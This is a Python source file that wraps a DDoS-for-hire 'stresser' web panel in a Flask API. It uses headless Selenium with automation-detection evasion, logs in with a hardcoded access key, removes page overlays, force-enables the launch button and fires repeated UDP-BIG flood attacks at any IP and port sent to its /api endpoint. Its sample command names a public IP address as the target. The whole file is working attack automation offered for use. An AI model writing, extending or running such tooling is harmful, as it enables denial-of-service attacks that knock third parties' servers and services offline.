from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys

app = Flask(__name__)
task_queue = queue.Queue()

# --- CONFIG ---
BASE_URL = "https://retrostress.net"
ACCESS_KEY = "46005d16f78b4a149163a654e0bfc4634b94c68940fb43cfb84730b7cab6c119"
DELAY_BETWEEN_ROUNDS_MS = 500  # milliseconds between rounds (change this value as needed)

driver = None
wait = None

def setup_browser():
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    chrome_options.add_argument("--disable-gpu")
    
    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service, options=chrome_options)
    return driver

def init_session():
    global driver, wait
    print("[*] Initializing Session...")
    
    driver = setup_browser()
    wait = WebDriverWait(driver, 30)
    
    driver.get(f"{BASE_URL}/auth")
    time.sleep(5)
    
    try:
        key_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        key_input.send_keys(ACCESS_KEY)
        print("[+] Access key entered")
        time.sleep(2)
        
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        print("[+] Login clicked")
        
        time.sleep(10)
        driver.get(f"{BASE_URL}/panel")
        time.sleep(5)
        print("[+] Panel loaded")
        return True
        
    except Exception as e:
        print(f"[-] Init Error: {e}")
        return False

def clear_field(element):
    element.click()
    element.send_keys(Keys.CONTROL + "a")
    element.send_keys(BACKSPACE)
    time.sleep(0.05)  # Reduced from 0.2 to 0.05 seconds

def launch_attack(target_ip, target_port, duration):
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    driver.get(f"{BASE_URL}/panel")
    time.sleep(0.5)  # Reduced from 3 to 0.5 seconds
    
    # Remove overlays
    driver.execute_script("""
        var overlays = document.querySelectorAll('.mud-overlay');
        overlays.forEach(el => el.remove());
    """)
    time.sleep(0.1)  # Reduced from 0.5 to 0.1 seconds
    
    # Fill IP
    ip_input = driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
    clear_field(ip_input)
    ip_input.send_keys(target_ip)
    
    # Fill Port
    port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
    clear_field(port_input)
    port_input.send_keys(str(target_port))
    time.sleep(0.1)  # Reduced from 0.5 to 0.1 seconds
    
    # Select UDP
    udp_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'UDP')]")
    for btn in udp_btns:
        if "UDP" in btn.text:
            driver.execute_script("arguments[0].click();", btn)
            break
    time.sleep(0.1)  # Reduced from 0.5 to 0.1 seconds
    
    # Select method
    method_inputs = driver.find_elements(By.CSS_SELECTOR, ".method-autocomplete input")
    if method_inputs:
        clear_field(method_inputs[0])
        method_inputs[0].send_keys("UDP-BIG")
        time.sleep(0.1)  # Reduced from 0.5 to 0.1 seconds
        method_inputs[0].send_keys(Keys.ENTER)
    time.sleep(0.1)  # Reduced from 0.5 to 0.1 seconds
    
    # Set duration
    duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
    if len(duration_inputs) > 1:
        clear_field(duration_inputs[1])
        duration_inputs[1].send_keys(str(duration))
    time.sleep(0.1)  # Reduced from 0.5 to 0.1 seconds
    
    # Click execute
    execute_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
    driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
    time.sleep(0.1)  # Reduced from 0.5 to 0.1 seconds
    driver.execute_script("arguments[0].click();", execute_btn)
    
    print(f"[✓] Attack sent!")
    return True

def worker():
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print(f"Delay between rounds: {DELAY_BETWEEN_ROUNDS_MS}ms")
        print("="*60)
        
        try:
            rounds = max(1, int(total_time) // 30)
            
            for round_num in range(rounds):
                print(f"\n[*] Round {round_num + 1}/{rounds}")
                
                success = launch_attack(target_ip, target_port, 30)
                
                if success and round_num < rounds - 1:
                    delay_seconds = DELAY_BETWEEN_ROUNDS_MS / 1000.0
                    print(f"[*] Waiting {DELAY_BETWEEN_ROUNDS_MS}ms before next round...")
                    time.sleep(delay_seconds)
                    
            print(f"\n[✓] Attack completed!")
            
        except Exception as e:
            print(f"[-] Error: {e}")
            
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    # Optional parameter to override delay between rounds
    custom_delay = request.args.get('delay_ms')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not requested_time:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    task_queue.put((ip, port, requested_time))
    rounds = max(1, int(requested_time) // 30)
    
    return jsonify({
        "status": "queued",
        "message": "Attack added to queue",
        "ip": ip,
        "port": port,
        "duration": int(requested_time),
        "rounds": rounds,
        "delay_between_rounds_ms": DELAY_BETWEEN_ROUNDS_MS,
        "queue_position": task_queue.qsize()
    })

@app.route('/config', methods=['GET', 'POST'])
def config():
    global DELAY_BETWEEN_ROUNDS_MS
    
    if request.method == 'POST':
        data = request.get_json()
        if data and 'delay_ms' in data:
            DELAY_BETWEEN_ROUNDS_MS = max(0, int(data['delay_ms']))
            return jsonify({
                "status": "success",
                "delay_between_rounds_ms": DELAY_BETWEEN_ROUNDS_MS
            })
        return jsonify({"status": "error", "message": "Missing delay_ms"}), 400
    
    return jsonify({
        "delay_between_rounds_ms": DELAY_BETWEEN_ROUNDS_MS
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize(),
        "delay_between_rounds_ms": DELAY_BETWEEN_ROUNDS_MS
    })

if __name__ == "__main__":
    print("="*60)
    print("RETROSTRESS API - MILLISECOND DELAY VERSION")
    print("="*60)
    
    if not init_session():
        print("[-] Failed to initialize")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print(f"[+] Delay between rounds: {DELAY_BETWEEN_ROUNDS_MS}ms")
    print("\n📡 TEST:")
    print("   curl 'http://localhost:5001/api?ip=20.198.76.208&port=28828&time=180'")
    print("\n⚙️  CHANGE DELAY:")
    print("   curl -X POST 'http://localhost:5001/config' -H 'Content-Type: application/json' -d '{\"delay_ms\": 100}'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)